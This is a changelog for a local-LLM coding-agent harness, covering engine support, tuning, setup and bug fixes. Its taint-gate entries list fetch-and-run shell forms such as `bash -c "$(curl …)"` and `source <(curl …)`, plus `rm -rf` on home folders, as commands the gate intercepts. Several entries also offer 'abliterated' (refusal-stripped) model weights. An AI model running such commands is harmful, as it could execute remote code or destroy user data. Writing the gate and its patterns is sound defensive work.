- `extensions/tool-hardening/index.ts` trims verbose `read`, `edit`, and `bash` tool descriptions and schema metadata (~194 fewer fixed tokens per call).

## 2.15.0 - 2026-12-17

Hardened core pi tools (`tool-hardening`), instant cached config menu and GPU detection, automated upstream engine watching, and engine/toolchain bumps across the stack.

### Added
- `extensions/tool-hardening/` wraps pi's `bash`, `read`, `edit`, and `write` tools: accepts cross-harness argument aliases (`file_path`, `cmd`, `old_string`, `timeoutSeconds`) with loud missing-argument errors, returns a compact line-numbered diff after `edit`, labels `read` images with their file path, and runs POSIX `bash` with a 300s default timeout (`HARNESS_BASH_TIMEOUT`) and file-backed stdio so `&` background jobs survive completion and foreground timeouts (`TOOL_HARDENING_DISABLED=1` disables it). `extensions/taint-gate.ts` shares its Linux `bwrap` sandbox through `harness-profile`'s `setBashWrap`/`wrapBash` hook instead of registering a second `bash` tool.
- `watch-engines.py` polls upstream engine releases and dispatches automated update workers via Paseo.
- Day-1 support for Strata v0.2.33 (`STRATA_DRAFTING`/`STRATA_LOOP`, Qwen4 main engine docs), osmos v0.31.2 (`ud-q2_k_xl-1214` pack), and DeepSeek-V4.1-Flash-1214 Maya-S on Maya v1.2.22.

### Changed
- `./harness config` opens immediately using a disk cache with background engine/tool probes, and GPU detection plus the harness update check are cached or deferred to the background.
- Improved stale CLI tool update UX across `--doctor`, setup, `./harness config`, and `/harness-update`.
- Bumped default engine and toolchain pins: pi 1.10.0, serena-agent 2.1.0, semble 0.9.2, Maya v1.2.22, CIRU Qwen4 MASTERCLASS/CROWN/Ultra HF pins, halogen Qwen4 0.23.5, gufo 0.43.0, and llama.cpp Vulkan/ROCm b13753.

### Fixed
- `install-tools` reads the stale CLI list on fd 3 so `prompt_yn` keeps TTY stdin during interactive updates.

## 2.14.0 - 2026-12-17

Llama.cpp and hrx-loom monitor support, one tune and share layout across the harness, and a tools group in the setup and config menus.

### Added
- `./harness monitor` and `scripts/halogen-top.sh` support llama.cpp-style `/metrics` (`--llama`: gufo, Kyojin, strix-llama.cpp, llama-server) and CIRU Qwen4 on hrx-loom (`--loom`, `:18753`); monitor probes any engine's `/metrics` and picks the matching view.
- The setup wizard's first menu and `./harness config` have a `── tools` group (`monitor`, `tune`, `bench`, `status`, `doctor`): picking a row runs it and returns to the menu. Both menus also show a `next` line in their notes (`./start.sh ~/your-project` when the saved engine is up, `./setup.sh --doctor` when it is down, `./setup.sh` when nothing is configured).

### Changed
- Tune screens across `./harness tune`, the setup tune step, `./harness bench --share` and `./harness config` re-tune now use one layout: a tuning header with an estimated duration, one-line progress with elapsed time, labeled summary rows (`tune`, `system`, `decode`, `prefill`, `streams`, `parallel`) matching the ready screen, and warnings with the rollback command on its own line. The community offer is a menu (tune only or tune plus a row) and the post prompt is a menu (post, view the exact post first, or don't post) instead of raw `y/N` input.
- Setup polish: the quant menu uses engine-specific model labels, the model table falls back to single-space columns on narrow terminals, `scripts/install-maya.sh` asks once before running Maya's setup on an existing checkout, and an empty answer at the endpoint context prompt keeps 32768.

### Fixed
- `setup/entries.py` keeps only `text` and `image` in a model's `input` (falling back to `text`), so servers advertising `video` such as Maya's `/v1/models` no longer write an invalid `models.json` that made pi warn `Invalid models.json schema` at startup.
- Esc in the setup menus now goes back one level: an engine's model and weights submenus return to `Which engine?` with the cursor on that engine (also in `./harness config`), and answering `No` to `Continue?` returns to the first menu with the answers kept instead of exiting with `nothing changed`.

## 2.13.1 - 2026-12-16

Valid `models.json` when a server advertises input types pi does not accept.

### Fixed
- `setup/entries.py` keeps only `text` and `image` in a model's `input` (falling back to `text`), so servers advertising `video` such as Maya's `/v1/models` no longer write an invalid `models.json` that made pi warn `Invalid models.json schema` at startup.

## 2.13.0 - 2026-12-16

Project Maya support, DeepSeek-V4.1-Flash-1214 q5k-dense overlay and osmos memory headroom, safe Kyojin upgrades, and tighter taint-gate checks.

### Added
- Project Maya support (`maya`): `server/start-maya.sh`, `scripts/install-maya.sh` (clones the tested release 1.2.19 and runs Maya's setup), `scripts/upgrade-maya.sh` (checks out releases, restarts, runs acceptance, rolls back on failure and pins `MAYA_TAG` for `./harness config` rollback), `./setup.sh --maya [url]`, `setup.ps1 -Engine maya`, and Maya detection on its shared `:8080` port by `/health`'s `max_context`. Catalog entries cover GLM-5.3-Flash, DeepSeek-V4.1-Flash-1214, DeepSeek-V4.1-Flash, MiniMax-M3.1-Flash, Hy4-Flash, Inkling 2 Small, Inkling 2 Mini, Qwen4-35B-A3B, Ling-3.2-air and CYBER-FROST Flash-Next.
- Maya hardware-aware model sizes: GLM-5.3-Flash and Hy4-Flash gain `maya_opts` variants (XS/S24/S/M/L and XS/S/M/L) chosen from VRAM + RAM, with MiniMax and Ling also picking their larger size on bigger boxes; `model-info` exposes the dynamic `maya`/`maya_cfg` and `server/start-maya.sh` falls back to the default config.
- Maya ablation toggle in `./harness config` (`ablation on|off`): reruns Maya's setup with `--ablation`, sets `ablate.default` for GLM-5.3-Flash, DeepSeek, MiniMax, Inkling 2 Mini and Qwen4, and keeps the choice in `harness-maya-ablation`.
- Maya pruning and monitoring: `./harness prune maya` finds unreferenced model folders under Maya's models root without touching configured models or the checkout, and `./harness monitor` uses `scripts/halogen-top.sh --maya` for Maya's `/metrics/prometheus`.
- Desktop Maya recommendation in `./harness recommend`: 32-63 GB RAM with 56+ GB VRAM+RAM recommends Hy4-Flash Maya-XS, and 64+ GB RAM with 128+ GB VRAM+RAM recommends GLM-5.3-Flash; Strata keeps small-model boxes and the 128 GB-VRAM Flash-Next route.
- DeepSeek-V4.1-Flash-1214 on osmos: third pack `ud-iq1_m-1214` (`deepseek-1214-ud`, Unsloth's `UD-IQ1_M`, ~347 GB, needs libosmos v0.30.2+), the 4.25 GB `--q5k-dense` Q5_K overlay installed by default on `osmos-evo-1214-s` and `ud-iq1_m-1214` (opt-in on `osmos-evo-1214`, where it slows greedy/agent decode), toggled in `./harness config` or with `OSMOS_Q5K_DENSE=0|1`, and `--npu` passed when `osmos-serve` links XRT.
- Kyojin upgrade flow: `scripts/upgrade-kyojin.sh [tag]` pulls the newest GitHub release image, restarts Kyojin, runs the acceptance battery, and pins on success; any failed check stops the new image and restarts the previous pin. The profile update check points at it and `tests/upgrade-kyojin.test.sh` covers upgrade, rollback and pin persistence in CI.
- CI coverage: `tests/upgrade-maya.test.sh` (upgrade, local edits, conflict refusal, slow-decode and dead-start rollbacks, non-Maya server on the port) runs in CI, and `tests/e2e-setup.sh` tests `setup.sh --maya` against a Maya-shaped stub.

### Changed
- Community-benchmark prompts in setup and `./harness tune` say the first yes only measures a row (posting is confirmed after the numbers), name the target repo for the public issue, and accept `yes`/`no`; a typo at the first prompt no longer counts as a final decline.
- `./harness tune` now opens with a `== tuning <engine> · <model> (prefill + decode, <2 min) ==` header instead of starting at the community-matrix question, and `./harness tune`/`./harness bench` show per-request progress in place on a terminal (the same one-line style as the community run).
- osmos memory headroom preset: `./harness config` -> `osmos memory` switches between the default 8 GiB RAM kept free (14 with the sidecar) and tight 4 GiB (10 with it, about +6% decode); `OSMOS_FILL_GIB` and explicit `fill_gib` in `osmos.json` still win.
- Maya install preview and confirmation: `scripts/install-maya.sh` prints `--plan` for qwen4 models and asks before running Maya's setup unless `--yes` is passed; the ablation choice is shown in setup's config summary.
- Taint gate: local-only commands (localhost curl/wget, `/dev/tcp/localhost`, local rsync) no longer trip after outside content, quoted text such as `rm` in a commit message is ignored, and `>/dev/null` or `2>&1` does not count as writing `.env`.
- Setup and installer polish: libosmos `have` lines collapse into one count and fetch/removed lines show basenames, non-halogen installs remove leftover NPU extensions, and config and engine menu lookups are cached.

### Fixed
- `scripts/harness-events.py` skips half-written or non-object session lines and reports when a session has no readable timestamps; `extensions/tool-trim` shrinks the head and tail it keeps so trimmed output fits the character limit.

## 2.12.0 - 2026-12-16

DeepSeek-V4.1-Flash-1214 on osmos, default multi-stream serving with desktop RAM headroom on osmos, 8-slot Qwen4 concurrency on Halogen, and cleaner cloud model footer stats.

### Added
- DeepSeek-V4.1-Flash-1214 support on osmos (`libosmos` v0.30.0+): adds the `DeepSeek-V4.1-1214` route with both `osmos-evo-1214-s` (`deepseek-1214-s`, Strix Halo 128 GB edition, ~332 GB) and `osmos-evo-1214` (`deepseek-1214`, zero 1-bit pack, ~362 GB) at 1M context, enforces `osmos_min` `0.30.0`, keeps both packs on stock weights when `harness-weights` is set to `abliterated`, names them separately in pi's model list and footer, and tracks libosmos v0.30.0's `<models>/engram/` shared-Engram copies in `./harness prune`.
- Multi-stream serving and desktop memory headroom for osmos by default: `server/osmos-budget.py` injects `"parallel": 8` (`OSMOS_PARALLEL` overrides) and `"fill_gib": 8` when the sidecar is off (`14` when on; `OSMOS_FILL_GIB` overrides; explicit values in `osmos.json` win), and `auto` parallel subagents cap at 4 on osmos so concurrent tasks stay responsive without starving desktop apps or triggering zram spikes.

### Changed
- Halogen Qwen4 concurrency: `server/start-halogen.sh` now sets `HALOGEN_KV_SLOTS` to 8 on 96+ GB hosts (4 on smaller machines; `HALOGEN_KV_SLOTS` overrides) so Halogen 0.22.4 serves up to 8 concurrent streams with drafting over one pooled KV.
- osmos upgrade and setup prompts: `scripts/upgrade-osmos.sh` prints `~`-shortened paths, distinguishes stopped from running servers, and points rollbacks to `./harness config`; setup and `./harness use` collapse live download progress in place, default required engine upgrades to Yes, and tighten menu legends.

### Fixed
- Cloud model footer stats and antigravity usage: `extensions/harness-status` now skips client-side t/s and prefill rates for cloud providers, deduplicates antigravity's intermediate `cacheRead: 0` running estimates so branch token totals and cache hit % stay accurate, formats million-token counts as `M` instead of `1000.0k`, and stops duplicating the `agy-usage` status pill.

## 2.11.1 - 2026-12-15

### Fixed
- `setup/adopt.py` (`./setup.sh`, `./harness refresh`, and `setup.ps1`) now installs `extensions/subagent/agents/*.md` into `~/.pi/agent/agents/` when missing and updates unedited copies of older shipped agent files (by SHA-256), leaving user-edited agents untouched. Previously, fresh installs had no user-level agents (`Available agents: none`) and upgrading installs kept old `scout.md` copies without `thinking: low` or `mcp__semble__search`.

## 2.11.0 - 2026-12-15

Parallel coding agents out of the box. Setup now measures how many streams your GPU scales to, opens multi-stream slots on CIRU, gufo, and `strix-llama.cpp`, and runs `pi` subagents in parallel so multi-file reviews and edits finish much faster (up to 368.7 t/s across 8 streams on CIRU MASTERCLASS v6.1, 2.69x single-stream speed, and 21.7 s vs 76.5 s on an 8-file codebase review). Also adds CIRU coding presets (`balanced`, `interactive`, `long-1m`, `64gb`), CIRU CROWN support, live parallel progress with per-worker turn/token counts, a relaxed bash sandbox that keeps local servers and GPUs working while hiding credentials, and fixes thinking models cutting off early.

### Added
- Parallel stream probing and benchmarking: `./harness tune` measures 1, 2, 4, and 8 streams automatically, `./harness bench --streams` lets you test multi-stream speed anytime, and `./harness config -> parallel` sets how many `pi` subagents run at once.
- CIRU coding presets and CROWN weights: `./harness config -> preset` switches between `balanced` (4-stream multi-agent default on 256K fixed KV), `interactive` (fastest single-stream replies via DFlash2, 204.7 t/s on code), `long-1m` (1M context on 96+ GB machines), and `64gb` (fits 64 GB hosts). CIRU CROWN (`qwen4-crown`) is also available in setup and `./harness use`.
- Live parallel subagent progress and `thinking:` frontmatter cap: running batches show elapsed time, active thinking level, and per-worker turns/output tokens. `scout.md` sets `thinking: low` for fast file discovery, and agent frontmatter can only lower thinking below your session level, never escalate it.
- Sandbox control in `./harness config -> sandbox` and `/sandbox`: new `relaxed` default keeps your root filesystem read-only and hides SSH/auth secrets when tainted, while still letting local LLM servers and GPU tools work. Switch to `tainted` (no network), `always`, or `off` anytime without restarting.

### Changed
- Qwen4-35B-A3B on CIRU moves to MASTERCLASS v6.1 (16-slot prefix cache and DFlash2 draft included), hitting 368.7 t/s raw decode at 8 streams and 155-165 t/s effective at 4 streams with 77-79% prefix-cache hit rate on multi-turn thinking audits.
- Multi-stream server slots and subagent polish: `gufo` opens 4 sessions for Qwen4 on 96+ GB hosts (2 on smaller boxes), `strix-llama.cpp` opens 2 slots for Qwen4 at 262K context with no extra RAM, `auto` subagents default to 4 on CIRU `balanced` (and `streams - 1` on other engines), empty replies are flagged as failures instead of silent passes, and parallel runs show wall time, total t/s, and cache hit rate.
- Unified `./harness use` and setup planning UX, richer footer status pills, and cleaner `./harness prune` accounting.

### Fixed
- Thinking models no longer stop mid-thought at an 8,192-token output cap. Qwen4 on CIRU at xhigh thinking spent 4-8k tokens thinking per turn, hit the cap on a codebase audit and ended the session with no message. Setup now gives every reasoning model an eighth of its window, at most 32,768 tokens; Only halogen Flash-Next keeps 8,192, still unverified at 262k; halogen 0.22.4 with Qwen4 accepted 32,768 at a 71k-token prompt and generated 12,000 tokens. `./harness tune` no longer caches maxTokens, so an old 8,192 in `harness-tuned.json` stops overriding the new default. The undocumented 4,096 caps on Inkling 2, Hy4, GLM-5.3 and DeepSeek are gone too. A reply that still hits its cap shows a warning with the fix (`/tune maxTokens` or a lower thinking level).

## 2.10.0 - 2026-12-08

Qwen4-35B-A3B on CIRU through hrx-loom 0.3.0 (MASTERCLASS: 162.0 t/s decode on code, measured here) and on halogen 0.22.4 with its drafter-v2 head. The shared GGUF moves to Qwen's 2026-12-07 MTP update and existing copies are patched in place (0.6 GB, not 24.7). The model menu opens with Qwen4, ranks engines by what `./harness tune` measured and shows prefill beside decode. Abliterated Qwen4 and a vision toggle arrive in `./harness config`, plus a long list of fixes from an audit.

### Added
- `./harness config` -> vision: turn image input off to leave the vision tower or projector unloaded (about 1 GB). The row shows on halogen (Flash-Next, stock Qwen4) and strix-llama.cpp (Qwen4). Turning vision off offers a restart; turning it on while the engine runs restarts it, so pi never sends screenshots to a server without its vision part. With vision off, pi's model entry drops `image` and pi stops sending screenshots. gufo has no row: it loads the mmproj beside the model on its own and has no flag to skip it. `VISION=` and `QWEN4_MMPROJ=` still override the setting.
- Abliterated Qwen4-35B-A3B from `./harness config` -> weights on halogen (Quat3rnion's ht4, text only), gufo and strix-llama.cpp (SC117's UD-Q4_K_XL; shard 2 is hard-linked from the stock copy, so the download is 24.7 GB). `scripts/download-abliterated.sh` fetches them beside the stock files. CIRU, osmos and Strata stay stock.
- Qwen4-35B-A3B on CIRU via `hrx-loom 0.3.0` (`loom-serve` on `:18753`, separate `~/.venvs/ciru-loom` venv so Qwen4 skips the 20 GB vLLM venv). Supports both `ciruai/Qwen4-35B-A3B-Ciru-MASTERCLASS` (`qwen4-q4`, ~44 GB: a G4/G3 core shard, a Q8_0 PLE shard and an MTP draft built from Qwen's 2026-12-07 head; reported 153 t/s decode / 3,887 t/s prefill; its `model.json` has eight presets, so the launcher passes `--preset=vision-mtp-256k`, the 262K / 8-row layout, and `CIRU_LOOM_PRESET` picks another) and `ciruai/Qwen4-35B-A3B-CiruHaloUltra` (`qwen4-ultra`, ~62 GB, Q8_0, reported 77.7 t/s decode / 94.5% BF16 top-1 agreement), ranked second in the Qwen4 route after halogen on 128 GB Strix Halo boxes (route order from reported figures). Defaults to `--pool_backing=fixed`; `CIRU_LOOM_POOL=elastic` switches to elastic memory, sized by `CIRU_LOOM_MEM_BYTES`. The engine menu shows it as `hrx-loom v0.3.0` and the update check compares against hrx-loom on PyPI; `CIRU_LOOM_VERSION=<new> server/start-ciru.sh --install` reinstalls into the existing venv. Measured here with `./harness bench --share` on MASTERCLASS: 162.0 t/s decode on code, 3,433 t/s prefill at 16K.

### Changed
- Qwen4-35B-A3B on halogen moves to the 0.22.4 image (pinned by digest) and its `qwen4-35b-a3b-drafter-v2.hgn` draft head (510 MB). That head starts from Qwen's 2026-12-07 one, and halogen reports 4% faster greedy decode and 5% faster sampled decode with the same replies. `--check` now asks for the v2 file, so `--install` fetches just that file into an existing folder. The abliterated pack keeps its own v1 drafter. Since 0.22.3, a request that sends no `temperature` samples with Qwen's settings (1.0 / 0.95 / 20) and is no longer greedy.
- Qwen4-35B-A3B on gufo and strix-llama.cpp pins `unsloth/Qwen4-35B-A3B-GGUF` at `252c8a4e`, which carries Qwen's 2026-12-07 MTP update (shard 1 and `MTP/mtp-Qwen4-35B-A3B-Q8_0.gguf` changed; shard 2 and the projector did not). Unsloth reports mean accepted length 2.51 to 3.07 at 3 draft tokens (B200). The next start updates copies already on disk: `./start.sh` asks, `./setup.sh` lists the step under "about to". `scripts/update-qwen4-mtp.sh` patches shard 1 in place with Unsloth's `graft_mtp.py` (0.6 GB instead of 24.7 GB) and downloads the Q8_0 MTP file again (2 GB) where it is on disk. The first check reads shard 1 once (23 GiB, 20 s here); later checks skip untouched files.
- `scripts/verify-hf.py` also remembers the hash of a file that does not match, so checking an untouched older file costs nothing after the first time.
- `./harness tune` results for Qwen4-35B-A3B on gufo, strix-llama.cpp and Strata record the MTP draft head they ran (`mtp`: `1204` before Qwen's 2026-12-07 update, `1207` from it), and the head is part of the result's key as the quant is. After the update the three engines read as unmeasured until the next probe, and the model menu no longer ranks them on a result with the other head. `./harness status` shows the head the engine runs, the probe's result line names the head it measured, and the update step ends by saying that gufo, strix-llama.cpp and Strata share the files.
- `./harness bench --share` posts the MTP head with a Qwen4 row, and the community matrix lists a row with another head as its own model line (`qwen4-q4 (MTP 12-04)`). The shared-GGUF rows of 2026-12-04 to 12-07 carry `1204`; the halogen, CIRU and osmos rows carry no label because their packs' head was not checked.
- The model menu in `./setup.sh` opens with Qwen4-35B-A3B, one row for each engine that can run it on this box, fastest first. Inkling 2 Mini follows, then every other model sorted by t/s. Flash-Next on halogen keeps the recommended tag (Inkling 2 Mini under 128 GB), so the tag no longer marks the top row.
- A model row uses the engine that `./harness tune` measured fastest on this box. Until something is measured, the route order in `profiles.json` decides.
- The model and engine menus show prefill next to decode (`114.5 tg  3.1k pp`). Both come from this box's `./harness tune` result; the model menu falls back to the route's published figure, marked `~`. The model menu drops its details column (`35B MoE, vision`) to make room, along with the `short` field in `profiles.json` it came from. Measured prefill depth varies by result (bench-v1 at 8K, share-v1 at 16K).
- The `commit` tool and `/commit` commit only what is staged when something is; with nothing staged they still take every change (`git add -A`). They used to run `git add -A` every time, so untracked files went in even after you staged a selection.
- README, BENCHMARKS.md and ENGINES.md list Qwen4-35B-A3B's measured speeds on this box (`share-v1`, 2026-12-04 to 12-08): CIRU 162.0 t/s decode on code, halogen 0.22.4 140.2, gufo 114.6, osmos 72.8, strix-llama.cpp 58.4. ENGINES.md adds Qwen4 to the engine table and the route list.
- `./start.sh` checks for an engine release and offers the upgrade once a day per engine, not on every start (about 1 s of network each time, and after a "no" it asked again on the next start). pi's footer keeps its hourly check.

### Fixed
- `scripts/hf-progress.py` printed a traceback when `hf_dl` had nothing left to fetch (a `0.0` total), for example on the MTP file of a copy that was already current.
- The model menu claimed "halogen runs it faster (110.5 t/s)" while CIRU measured 114.5 t/s. That note now appears only when the other engine's figure is higher.
- `./harness prune` no longer lists a folder your shell points gufo or Kyojin at (`GUFO_MODELS_DIR`, `GUFO_MODEL`, `GUFO_27B_DIR`, `KYOJIN_MODEL_DIR`). With `GUFO_MODELS_DIR` exported, it offered your whole gufo models folder as "Inkling 2 Mini", and `--yes` deleted it.
- `./harness report` shows a custom endpoint's URL as `<endpoint>` in the doctor's lines too. When the endpoint was down, its host and any password in the URL went into the report.
- The bench bot rejects a row with a link (`://` or `www.`) in a text field. GitHub turned a bare URL in a GPU name into a live link on the README.
- taint-gate asks before writes under `~/.config/systemd/user/` after outside content, as it already did for cron and autostart.
- `read_media` ids no longer repeat after a restart. After `pi -c`, a newly read file could take an old id and get attached next to an earlier file's result.
- Qwen4 on osmos never counted as installed. `start-osmos.sh --check` looked for a file named `inline` (the MTP drafter lives in the model) and for shard 2, which the pack's Engram table replaces. Every start ran the installer's ~3 min sizing, `upgrade-osmos.sh` refused, and a headless `./harness up` never started osmos. The installer path now passes `OSMOS_PORT` too; it took the first free port from 8091.
- `./setup.sh --halogen auto` ran the Flash-Next image on Qwen4's file, or offered Flash-Next downloads to a Flint user. It now hands Qwen4 and Flint to the launcher's own branch. `./harness up` (after a failed start) and the voice toggle in `./harness config` no longer start halogen through setup.sh.
- `./harness config` kept the old engine's release in the upgrade row after an engine switch, and picking that row upgraded the new engine.
- Picking Hy4-Flash on Strata replaced a saved SQ-96 or SQ-128 with SQ-64 without a question. The quant menu now lists all three.
- The "on disk" tag and the download line ("reuses weights on disk") counted any Strata pack of the same family: next to an SQ-20 install, SQ-15 and SQ-10 showed as on disk. Flint on halogen never showed as on disk.
- `server/start-ciru.sh --install` exited 0 after a failed download.
- Uninstall backs up `progress/` before it deletes it, also removes `harness-vision` and `harness-pin-declined`, removes the provider of every engine the wizard set up (it left osmos, CIRU, Kyojin and strix-llama.cpp), and exits 1 when step 5 fails instead of printing DONE.
- `/tree` with "No summary" still ran a ling-tiny summary and waited for it, and pi then dropped it. `/compact <instructions>` and `/tree`'s custom prompt now reach the sidecar; ling-tiny ignored both.
- A resumed `download-stock.sh` or `download-qwen38-27b.sh` counted hf's partial files as missing and could refuse for lack of space.
- Setup no longer adds `--project-from-cwd` to a Serena entry that has its own `--project`. Serena refuses to start with both.
- work-guard's commit reminder went quiet after the first screenshot of a session. It now fires once per burst of UI edits with no render since.
- `./setup.sh --strata` and `--gufo` printed "provider configured" when the engine was down and nothing was written. A broken `settings.json` left `models.json` changed behind a "left untouched" message.
- `./harness status` and `config` crashed on macOS, which has no `ss`.
- `server/start-qwen36.sh` stopped on an unset variable where it should print how to download Qwen3.6.
- The abliterated Flash-Next download for gufo took the MTP head and vision projector from Unsloth's moving `main` branch. It now uses the stock download's pinned revision.
- Windows: after a winget install, `setup.ps1` dropped the window's own PATH entries, so a pi found through fnm or nvm went missing. `-NoPi` no longer installs uv and Serena.
- `./harness use gufo` with Strata on :8080 wrote Strata's model id under provider gufo, and the next `./start.sh` opened pi on a model gufo does not serve. Another engine that `detect` names on the port now counts as "down": `use` asks to stop it and starts gufo, as for an engine that is not running. `./harness status` goes by the engine `detect` names, so it says gufo is down while Strata holds the port.
- taint-gate asks before `bash -c "$(curl …)"`, `python3 -c "$(curl …)"`, a bare `$(curl …)`, `source <(curl …)`, `. <(curl …)` and a download followed by `source` or `.`, fetch-and-run spellings it did not know. `cd DIR && rm -rf X` resolves X against DIR, so `cd ~ && rm -rf Documents` is gated like `rm -rf ~/Documents`.
- Stopping an engine stops only containers that run its own image (the engine's name or its repo name in the image ref). strata, strix-llama.cpp, Kyojin, osmos and CIRU were matched by port alone, so a container of yours on :8080 or :8091 that answered `/v1/models` was stopped as "Strata" or "osmos". osmos and CIRU never run in a container. `scripts/stop-all.sh` already had this rule.
- A provider key written by `apply()` (Strata's) makes `models.json` owner-only, as `./harness endpoint` does. On a 0644 file the key stayed readable by every local user.
- Compaction, `/tree` summaries and the repo map start `ling-tiny.service` when the sidecar's `/health` is down, as `commit` does. After a reboot they fell back to the main model or skipped until the first commit.
- `read_media` keeps the newest `PI_MAX_HISTORY_MEDIA` files in memory. Every file read in a session stayed there until pi exited.
- A second `/trim` no longer overwrites the `.bak` the first one wrote.

## 2.9.0 - 2026-12-04

Qwen4-35B-A3B on gufo and strix-llama.cpp (Halobox v1.2.0), plus automatic ModelScope fallback when Hugging Face stalls. Downloads show one progress line and stop on Ctrl-C, while Strata weight switches, gufo rollbacks, and NPU upgrades handle failures without losing state.

### Added
- Qwen4-35B-A3B (`qwen4-q4`, 35B MoE, 3B active, vision, MTP, Unsloth `UD-Q4_K_XL`, ~40 GB download) on gufo 0.40.0+ and strix-llama.cpp (`server-vulkan-b13672`, Halobox v1.2.0). gufo runs its built-in MTP (`GUFO_QWEN4_MTP_SIDECAR=1` uses the Q8_0 sidecar instead) and skips downloading the ~2 GB sidecar by default; strix-llama.cpp uses the Q8_0 sidecar (`QWEN4_MTP=0` disables). Both load `mmproj-BF16.gguf` (`QWEN4_MMPROJ=0` disables). **Not measured here:** gufo v0.40.0 reports ~82.1 t/s decode and 3,123-3,336 t/s prefill on a 128 GB Strix Halo; Halobox v1.2.0 reports ~55-58 t/s code decode and 1,850-2,117 t/s prefill.
- Downloads switch to ModelScope when Hugging Face stalls. If Hugging Face sends under 1 MB/s for a minute, setup stops `hf` once, fetches the files that ModelScope's copy of the repo has with the same SHA-256 (measured here: 31 MB/s while Hugging Face sent 0.03 MB/s), checks them against Hugging Face's hash again, and lets `hf` fetch the rest. ModelScope continues `hf`'s partial file, so nothing downloaded is lost. Hashes always come from huggingface.co, never from ModelScope. Today only Unsloth's repos (Qwen4, Flash-Next stock, 27B) are on ModelScope; the others stay on Hugging Face. `HF_MODELSCOPE=0` turns it off.

### Changed
- Setup numbers its steps as it runs them (`[2/5] download Qwen4-35B-A3B ...`), with the same wording as the "about to" list.
- Hugging Face downloads on a terminal show one line instead of hf's two bars: `12.4 / 36.2 GB · 24.0 MB/s · ~17 min left`. A resumed download starts the count where it stopped. Without a terminal, or with an hf too old for `--dry-run`, hf's own output stays. hf's messages print on their own line below it; a read timeout and hf's resume after it show as one short line naming the file. When no data arrives for 10 s, the line says so instead of "measuring speed".
- Setup asks once whether to pin pi packages that are not on the reviewed version, and runs the `pi install` commands itself. If you say no, the warning stays quiet until the reviewed versions change.
- At the gufo upgrade step, setup says whether the background image pull finished, is still running or failed. It starts that pull right after "Continue?", before the pi update.

### Fixed
- Ctrl-C did not stop a Hugging Face download. hf lets the files it is fetching finish after Ctrl-C, so it kept downloading whole shards after the wizard had exited, and the retry loop read its exit as a dropped connection and started it again. Ctrl-C now ends hf at once and says how to resume.
- Switching Strata (Docker) between stock and abliterated weights kept serving the old ones: the container writes its pack as root, the launcher's delete failed silently, and Strata reused the pack by name. The launcher now deletes it through the image and refuses to start if it is still there.
- A failed Strata upgrade came back at the next start: the rollback restarted the old digest but the tag already pointed at the failed image. The rollback now pins the old digest, and skips the re-pull when that image is still on disk (offline).
- `./harness prune` could list a folder of yours as a weight set when `QWEN36_GGUF` pointed into it (`~/Downloads/x.gguf` made `~/Downloads` deletable). It now ignores `QWEN36_GGUF`/`QWEN36_DIR` from your shell.
- Setup could run the upgrade offered for the first engine you picked after you went back and chose another. It now acts on the answer for the engine you end up with.
- The osmos rollback in `./harness config` always failed ("has commits that ... does not contain"). Going back to an older release tag works now; the osmos rollback also keeps the NPU build when a failed link deleted the binary.
- halogen: a GGUF checkpoint's one-slot limit (halogen #172) went back to two slots when memory was fragmented; the checkpoint search ignored `HALOGEN_MODELS` when `~/models` held an older copy (`ls` sorted the folders); a second start while halogen ran wrote 65K into pi's settings before failing on the port (it now follows the running server's log); and a Flint flag on the Flash-Next path started the engine inside the wizard instead of answering.
- Picking Hy4-Flash for osmos with Strata's `hy4-flash-sq64` saved started DeepSeek: the osmos id was never saved.
- A gufo rollback below the saved model's minimum version (Qwen4 needs 0.40.0) stopped gufo and then could not start it. It is refused first now.
- Every `./setup.sh` restarted a running Kyojin (and CIRU without a saved Inkling/Tess answer), reloading ~100 GB for nothing.
- strix-llama.cpp with no saved model, or one it cannot load: Python assumed Flash-Next (a ~108 GB download offer) while the launcher serves Qwen3.6. Both say Qwen3.6 now (`engines.llamacpp.model`).
- A saved gufo context from the Flash-Next recommendation capped Inkling 2 Mini and Qwen4 on gufo at 131K.
- The model menu in an 80-column window could cut off the row tagged "current"; that tag now moves to the note line like "recommended".
- halogen upgrade: a failed NPU file refresh stopped and restarted a healthy server (or started one that was off). It now restores the files and leaves the server alone, leaves halogen stopped after a failure if it was off before, and refuses while gufo, Strata, strix-llama.cpp or Kyojin hold the GPU.
- Ctrl-C or a closed terminal during a halogen, gufo, osmos or Strata upgrade skipped the rollback. They roll back now.
- CIRU's Inkling weights and DFlash2 drafter downloaded whatever the third-party repos held that day. Both are pinned to the commits measured here and verified after download (`CIRU_HF_REV`, `CIRU_DRAFT_REV` override).
- A 128 GB Strix Halo with a large BIOS VRAM carve-out (96 GB) reported ~30 GB RAM, so setup recommended Inkling on CIRU and hid halogen and osmos. The memory checks now count the carve-out on unified memory.
- Resuming a gufo abliterated download demanded the full 122 GB free even with most shards done; finished shards count now.
- The gufo upgrade waited 15 minutes when another engine held :8080 with gufo down. It refuses up front, and stops waiting when the new server dies.
- Strata's Docker image now matches more cards. A GTX 10, P100 or V100 on driver 580+ got `cuda13`, which no longer runs them; it now gets `cuda12`. An NVIDIA driver older than 575, which no image supports, and the Radeon 780M/890M iGPUs, which Strata publishes no image for, now get a source install instead of an image that fails. An AMD desktop whose iGPU the kernel lists before the graphics card now gets the card's image. `scripts/install-strata.sh` stops with the toolkit steps when Docker cannot reach the NVIDIA card, instead of letting the first start fail. A `STRATA_IMAGE` set to a `sycl` image gets Intel's device flags.
- Off a Strix Halo, `./harness config` hides the engines that cannot start there: halogen, gufo, CIRU and Kyojin, plus strix-llama.cpp on non-AMD cards. One that is running or saved stays listed.
- On NVIDIA and Intel boxes the Ling-tiny sidecar ran the AMD-only strix-llama.cpp image and failed on the missing `/dev/kfd`. Without an AMD GPU it now runs a `llama-server` from PATH or `~/.local/bin` (or `$LLAMA_SERVER`), and says so when there is none.
- `server/start-strata.sh --print-run`, `--print-dir` and `--check` on a box with no GPU and no Strata install stopped with "Strata not found" instead of answering empty. CI runs on such a box, so its Python tests failed there.
- Setup refused Qwen4-35B-A3B and Inkling 2 Mini on gufo even after you accepted the gufo upgrade they need ("gufo 0.38.1 cannot load Qwen4-35B-A3B ... Upgrade first"). It now checks the model against the version you are upgrading to, downloads Inkling with the new gufo image, and lists the model download under "about to". `scripts/upgrade-gufo.sh` checks the model files with the new image too.
- The Qwen4-35B-A3B download for gufo fetched only the projector and the MTP sidecar, then failed its integrity check on the two missing UD-Q4_K_XL shards. `hf download` takes one pattern per `--include`, so the shard pattern was dropped. The download now names each file, fetches both shards in parallel, and skips the ~2 GB sidecar unless `GUFO_QWEN4_MTP_SIDECAR=1`. The download hint in `server/start-qwen36.sh` had the same mistake.
